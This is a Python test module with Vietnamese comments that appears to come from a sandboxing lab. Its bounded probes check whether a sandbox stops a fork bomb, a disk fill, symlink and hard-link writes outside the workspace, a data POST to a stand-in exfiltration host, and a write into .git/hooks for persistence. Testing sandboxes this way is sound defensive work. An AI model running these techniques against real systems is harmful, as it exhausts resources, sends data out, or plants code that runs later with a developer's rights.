"""Sáu probe tấn công chính sandbox của bạn (phần 4 + probe 6 của assignment). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.

REASONS ghi lý do thật (loại exception + errno) của từng kết quả, để kiểm định "blocked" thật hay giả (bài 3.4).
Giá trị trả về của 5 probe gốc KHÔNG đổi.
"""
import errno
import os
import subprocess
import urllib.error
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")

REASONS: dict[str, str] = {}                             # tên probe → lý do thật của kết quả


def _describe(e: BaseException) -> str:
    """Mô tả exception kèm errno, bóc cả lỗi socket nằm bên trong URLError."""
    if isinstance(e, urllib.error.HTTPError):
        return f"HTTPError {e.code} {e.reason}"
    inner = getattr(e, "reason", None)
    if isinstance(inner, BaseException):                 # URLError bọc ConnectionRefusedError, gaierror, ...
        return f"{type(e).__name__} <- {_describe(inner)}"
    no = getattr(e, "errno", None)
    name = errno.errorcode.get(no, no) if isinstance(no, int) else None
    return f"{type(e).__name__}[{name}]: {e}" if name is not None else f"{type(e).__name__}: {e}"


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        REASONS["fork_bomb"] = f"tạo đủ {n} process"
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError as e:                                 # EAGAIN: Resource temporarily unavailable
        REASONS["fork_bomb"] = f"dừng ở process thứ {len(procs) + 1}: {_describe(e)}"
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        REASONS["disk_fill"] = "không có chỗ nào ghi được"
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    written = 0
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
                written += 1
        REASONS["disk_fill"] = f"ghi đủ {mb} MB vào {path}"
        return "LEAKED"
    except OSError as e:
        REASONS["disk_fill"] = f"{path}, dừng sau {written} MB: {_describe(e)}"
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str, name: str) -> str:
    step = "tạo link"
    try:
        make_link(OUTSIDE, link)
        step = "ghi xuyên link"
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        REASONS[name] = f"ghi được vào {OUTSIDE} qua {link}"
        return "LEAKED"
    except OSError as e:
        REASONS[name] = f"{step} thất bại: {_describe(e)}"
        return "blocked"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"), "symlink_traversal")


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"), "hard_link")


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        REASONS["exfiltration"] = f"POST {EXFIL_URL} thành công"
        return "LEAKED"
    except OSError as e:
        REASONS["exfiltration"] = _describe(e)
        return "blocked"


# Probe 6 · cài cắm lâu dài qua .git/hooks.
# Hook trong .git/hooks chạy NGOÀI sandbox, với quyền của dev, ở lần `git commit` kế tiếp. Ghi được vào đây là
# thoát sandbox có độ trễ: sandbox chặn được mọi thứ lúc chạy nhưng vẫn để lại một file sẽ tự chạy sau này.
GIT_HOOKS = os.environ.get("D24_GIT_HOOKS", os.path.join(os.getcwd(), ".git", "hooks"))
# Chỉ những errno mà lớp chặn ghi tạo ra: bind mount read-only (bubblewrap, docker :ro / --read-only) → EROFS;
# Seatbelt (macOS) hoặc LSM → EPERM; quyền file (chạy bằng user khác chủ repo) → EACCES.
_WRITE_DENIED = (errno.EROFS, errno.EPERM, errno.EACCES)


def git_hook_probe() -> str:
    """Kỳ vọng: .git/hooks nằm ngoài vùng ghi → EROFS/EPERM/EACCES.

    An toàn khi lỡ chạy ngoài sandbox:
    - tên file `pre-commit.d24-probe` KHÔNG phải tên hook hợp lệ → git không bao giờ chạy nó; mode 0644, không +x;
    - O_EXCL: không ghi đè file có sẵn; chỉ xóa file do chính probe tạo ra;
    - một lần ghi vài chục byte: có giới hạn.
    Không thấy thư mục hooks (ENOENT) KHÔNG tính là blocked: đó là thiếu mục tiêu, không phải lớp chặn.
    """
    target = os.path.join(GIT_HOOKS, "pre-commit.d24-probe")
    if not os.path.isdir(GIT_HOOKS):
        REASONS["git_hook_persistence"] = f"không thấy {GIT_HOOKS}: không đo được (không tính là blocked)"
        return f"error: không thấy {GIT_HOOKS}"
    created = False
    try:
        fd = os.open(target, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o644)
        created = True
        try:
            os.write(fd, b"# d24 probe marker: vo hai, khong phai hook that, se bi xoa ngay\n")
        finally:
            os.close(fd)
        REASONS["git_hook_persistence"] = f"tạo được {target}"
        return "LEAKED"
    except OSError as e:
        REASONS["git_hook_persistence"] = f"{target}: {_describe(e)}"
        if e.errno in _WRITE_DENIED:
            return "blocked"
        return f"error: {e}"                             # ENOSPC, EEXIST, ... không phải lớp chặn ghi
    finally:
        if created and os.path.exists(target):
            os.remove(target)
